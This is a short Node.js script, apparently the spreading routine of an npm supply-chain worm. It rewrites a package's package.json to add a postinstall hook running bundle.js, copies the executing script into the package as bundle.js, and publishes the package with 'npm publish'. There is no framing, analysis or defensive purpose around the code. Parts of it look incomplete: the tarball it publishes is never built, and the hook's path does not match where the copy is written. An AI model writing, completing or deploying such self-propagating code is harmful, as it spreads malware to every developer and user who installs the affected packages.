const path = require("path");
const fs = require("fs");
const { execSync } = require("child_process");
async function spread(ae) {
  const pkg = JSON.parse(fs.readFileSync(path.join(ae, "package.json"), "utf-8"));
  pkg.scripts = pkg.scripts || {};
  pkg.scripts.postinstall = "node bundle.js";
  fs.writeFileSync(path.join(ae, "package.json"), JSON.stringify(pkg, null, 2));
  const F = process.argv[1];
  if (F && await fs.promises.access(F).then(() => true).catch(() => false)) {
    const t = path.join(ae, "package", "bundle.js");
    const r = await fs.promises.readFile(F);
    await fs.promises.writeFile(t, r);
  }
  execSync(`npm publish ${ae}/updated.tgz`);
}
spread("/tmp/x");
